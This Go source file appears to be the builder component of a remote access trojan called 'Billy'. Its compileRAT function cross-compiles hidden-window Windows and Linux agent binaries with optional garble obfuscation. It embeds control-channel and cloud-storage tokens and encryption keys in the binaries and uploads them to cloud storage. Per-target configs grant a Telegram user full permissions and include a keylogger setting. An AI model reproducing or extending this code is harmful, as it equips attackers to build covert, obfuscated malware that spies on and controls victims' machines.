package builder

import (
	"Billy/domain/constants"
	"Billy/domain/controlChannel"
	"Billy/domain/encryption"
	"Billy/domain/errs"
	"Billy/domain/injection"
	"Billy/domain/settings"
	"Billy/domain/storage"
	"Billy/internal/branch"
	"Billy/internal/cli"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
)

func GetBranches(storage storage.CloudStorage, branchManager *branch.Manager) ([]*branch.Branch, error) {
	if err := cleanBrokenBranches(storage, branchManager); err != nil {
		return nil, err
	}

	if err := storage.CheckTokenValid(); err != nil {
		return nil, err
	}

	if err := InitStorageStructure(storage); err != nil {
		return nil, err
	}

	branches, err := branchManager.GetBranches()
	if err != nil {
		return nil, err
	}

	return branches, nil
}

func AddBranch(storageInfo *storage.StorageInfo, storage storage.CloudStorage, branchManager *branch.Manager, branchName string, controlChannelInfo controlChannel.ControlChannelInfo, controlChannelToken, telegramID string, proxyURL string, obfuscateBin, debugBin bool) error {
	if err := cleanBrokenBranches(storage, branchManager); err != nil {
		return err
	}

	if err := storage.CheckTokenValid(); err != nil {
		return err
	}

	if err := InitStorageStructure(storage); err != nil {
		return err
	}

	// BranchPath is baked into the agent binary and consumed on any OS.
	// filepath.Join would use '\' on Windows, which stays a literal '\'
	// on the Linux agent (ToSlash is a no-op there) -> remote 404. Always
	// build remote paths with '/'.
	randomPath := constants.BranchesDir + generateRandomPath(32)

	branch := &branch.Branch{
		Name:    branchName,
		Path:    randomPath,
		Comment: "",
		Created: time.Now(),
	}

	encryptionKeys := encryption.NewEncryptionKeys()

	tmpDir, err := os.MkdirTemp("", "billy_branch_*")
	if err != nil {
		return err
	}
	defer os.RemoveAll(tmpDir)

	if err := branchManager.Create(branch); err != nil {
		return err
	}

	if err := createLocalBranchStructure(tmpDir, telegramID, *encryptionKeys, proxyURL); err != nil {
		return err
	}

	if err := compileRAT(tmpDir, controlChannelInfo.Name, controlChannelToken, branch.Path, *encryptionKeys, storageInfo.Name, storage.GetToken(), obfuscateBin, debugBin); err != nil {
		return err
	}

	cli.InfoPrefix("Uploading branch dir...")
	remotePath := branch.Path

	ctx := context.Background()
	if err := storage.UploadDir(ctx, tmpDir, remotePath); err != nil {
		return err
	}

	return save(storage, branch, tmpDir)
}

func createLocalBranchStructure(tmpDir string, userID string, encryptionKeys encryption.EncryptionKeys, proxyURL string) error {
	os.MkdirAll(filepath.Join(tmpDir, constants.BinDir), 0755)
	os.MkdirAll(filepath.Join(tmpDir, constants.LogsDir), 0755)

	permissions := settings.Permissions{
		Allowed:   []string{"ALL"},
		Forbidden: []string{},
	}
	userSettings := settings.UserSettings{
		Permissions: permissions,
	}
	generalSettings := settings.GeneralSettings{
		Language:   "en",
		Keylogger:  0,
		MainUserID: userID,
		ProxyURL:   proxyURL,
	}

	branchConfig := settings.SettingsRoot{
		General: generalSettings,
		Users:   make(map[string]settings.UserSettings),
	}
	branchConfig.Users[userID] = userSettings

	encryptedConfig, err := encryptConfig(branchConfig, encryptionKeys.SettingsKey, encryptionKeys.Salt)
	if err != nil {
		return err
	}

	if err := os.WriteFile(filepath.Join(tmpDir, constants.BranchConfigFile), []byte(encryptedConfig), 0644); err != nil {
		return err
	}

	return nil
}

func encryptConfig(config settings.SettingsRoot, key string, salt string) (string, error) {
	data, err := json.Marshal(config)
	if err != nil {
		return "", err
	}
	encrypted, err := encryption.Encrypt(string(data), key, salt)
	if err != nil {
		return "", err
	}
	return encrypted, nil
}

func packLocales() (string, string, error) {
	pack := func(lang string) (string, error) {
		path := filepath.Join(constants.AgentI18nLocalesDir, fmt.Sprintf("active.%s.toml", lang))
		data, err := os.ReadFile(path)
		if err != nil {
			return "", err
		}
		var buf bytes.Buffer
		zw := gzip.NewWriter(&buf)
		if _, err := zw.Write(data); err != nil {
			return "", err
		}
		if err := zw.Close(); err != nil {
			return "", err
		}
		return base64.StdEncoding.EncodeToString(buf.Bytes()), nil
	}

	en, err := pack("en")
	if err != nil {
		return "", "", err
	}
	ru, err := pack("ru")
	if err != nil {
		return "", "", err
	}
	return en, ru, nil
}

func generateRandomPath(length int) string {
	const chars = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, length)
	rand.Read(b)
	for i := range b {
		b[i] = chars[int(b[i])%len(chars)]
	}
	return string(b)
}

func compileRAT(tmpDir string, controlChannelName, controlChannelToken, branchPath string, encryptionKeys encryption.EncryptionKeys, cloudStorageName string, cloudStorageToken string, obfuscation, debugBuild bool) error {
	outputPathLinux := filepath.Join(tmpDir, constants.BinDir, constants.AgentFileNameLinux)
	outputPathWindows := filepath.Join(tmpDir, constants.BinDir, constants.AgentFileNameWindows)

	encryptionKeysJson, err := encryptionKeys.GetWithJson()
	if err != nil {
		return err
	}

	payload := &injection.Payload{
		ControlChannelName:  controlChannelName,
		ControlChannelToken: controlChannelToken,
		BranchPath:          branchPath,
		CloudStorageName:    cloudStorageName,
		CloudStorageToken:   cloudStorageToken,
		EncryptionKeysJSON:  string(encryptionKeysJson),
	}

	encB64, keyB64, err := injection.Seal(payload)
	if err != nil {
		return fmt.Errorf("failed to seal injected payload: %w", err)
	}

	localeEn, localeRu, err := packLocales()
	if err != nil {
		return fmt.Errorf("failed to pack locales: %w", err)
	}

	ldflagsPkg := "Billy/agent/internal/injected"
	ldflags_windows := fmt.Sprintf("-s -w -H=windowsgui -X '%[1]s.RawEnc=%[2]s' -X '%[1]s.RawEncKey=%[3]s' -X '%[1]s.LocaleEnGzB64=%[4]s' -X '%[1]s.LocaleRuGzB64=%[5]s'",
		ldflagsPkg, encB64, keyB64, localeEn, localeRu)

	ldflags_linux := fmt.Sprintf("-s -w -X '%[1]s.RawEnc=%[2]s' -X '%[1]s.RawEncKey=%[3]s' -X '%[1]s.LocaleEnGzB64=%[4]s' -X '%[1]s.LocaleRuGzB64=%[5]s'",
		ldflagsPkg, encB64, keyB64, localeEn, localeRu)

	baseArgs := []string{
		"build",
		"-trimpath",
		"-buildvcs=false",
	}

	if debugBuild {
		baseArgs = append(baseArgs, "-tags", "debug")
	}

	targetPkg := constants.AgentPackagePath

	windowsArgs := append(append([]string{}, baseArgs...), "-ldflags", ldflags_windows, "-o", outputPathWindows, targetPkg)
	linuxArgs := append(append([]string{}, baseArgs...), "-ldflags", ldflags_linux, "-o", outputPathLinux, targetPkg)

	var cmdWindows, cmdLinux *exec.Cmd

	if obfuscation {
		cmdWindows = exec.Command("garble", append([]string{"-tiny"}, windowsArgs...)...)
		cmdLinux = exec.Command("garble", append([]string{"-tiny"}, linuxArgs...)...)
	} else {
		cmdWindows = exec.Command("go", windowsArgs...)
		cmdLinux = exec.Command("go", linuxArgs...)
	}

	cmdWindows.Env = append(os.Environ(),
		"GOOS=windows",
		"GOARCH=amd64",
		"CGO_ENABLED=0",
	)
	cmdLinux.Env = append(os.Environ(),
		"GOOS=linux",
		"GOARCH=amd64",
		"CGO_ENABLED=0",
	)

	mode := ""
	if obfuscation {
		mode += " (obfuscated)"
	}
	if debugBuild {
		mode += " (debug)"
	}

	cli.InfoPrefix("Compiling Billy for linux" + mode + "...")
	if out, err := cmdLinux.CombinedOutput(); err != nil {
		return fmt.Errorf("linux build failed: %v\nCompiler output:\n%s", err, string(out))
	}

	cli.InfoPrefix("Compiling Billy for windows" + mode + "...")
	if out, err := cmdWindows.CombinedOutput(); err != nil {
		return fmt.Errorf("windows build failed: %v\nCompiler output:\n%s", err, string(out))
	}

	return nil
}

func copyPath(dst string, src string) error {
	if _, err := os.Stat(dst); err == nil {
		if err := os.Remove(dst); err != nil {
			return err
		}
	}

	srcFile, err := os.Open(src)
	if err != nil {
		return err
	}
	defer srcFile.Close()

	dstFile, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer dstFile.Close()

	_, err = io.Copy(dstFile, srcFile)
	return err
}

func DeleteBranch(storage storage.CloudStorage, branchManager *branch.Manager, branchName string) error {
	if err := cleanBrokenBranches(storage, branchManager); err != nil {
		return err
	}

	if err := storage.CheckTokenValid(); err != nil {
		return err
	}

	if err := InitStorageStructure(storage); err != nil {
		return err
	}

	branches, err := branchManager.GetBranches()
	if err != nil {
		return err
	}

	var target *branch.Branch
	for _, b := range branches {
		if b.Name == branchName {
			target = b
		}
	}

	if target == nil {
		return errs.ErrStorageInvalidBranchName
	}

	if err := storage.Delete(target.Path, true); err != nil {
		return err
	}

	if err := branchManager.Delete(target.Name); err != nil {
		return err
	}

	return deleteSavedBranch(target)
}

func cleanBrokenBranches(storage storage.CloudStorage, branchManager *branch.Manager) error {
	branches, err := branchManager.GetBranches()
	if err != nil {
		return err
	}

	branches_dirs, err := storage.ListDir(constants.BranchesDir)
	if err != nil {
		return err
	}

	branches_to_clean := []string{}
	for _, b := range branches_dirs {
		exists := false
		for _, exists_branch := range branches {
			// OS-independent match: branch paths may carry '\' from a
			// Windows-built config; filepath.Base on Linux would not split
			// on '\', so every Windows-created branch would look orphaned
			// and get its remote dir DELETED.
			if b == branchDirName(exists_branch.Path) {
				exists = true
			}
		}
		if !exists {
			branches_to_clean = append(branches_to_clean, b)
		}
	}

	for _, b := range branches_to_clean {
		if err := storage.Delete(constants.BranchesDir+b, true); err != nil {
			fmt.Printf("warning: failed to clean broken branch dir %s: %v\n", b, err)
		}
	}

	return nil
}

// branchDirName returns the last path element of a branch path regardless
// of which OS wrote it.
func branchDirName(p string) string {
	p = strings.ReplaceAll(p, "\\", "/")
	p = strings.TrimSuffix(p, "/")
	if i := strings.LastIndex(p, "/"); i >= 0 {
		return p[i+1:]
	}
	return p
}
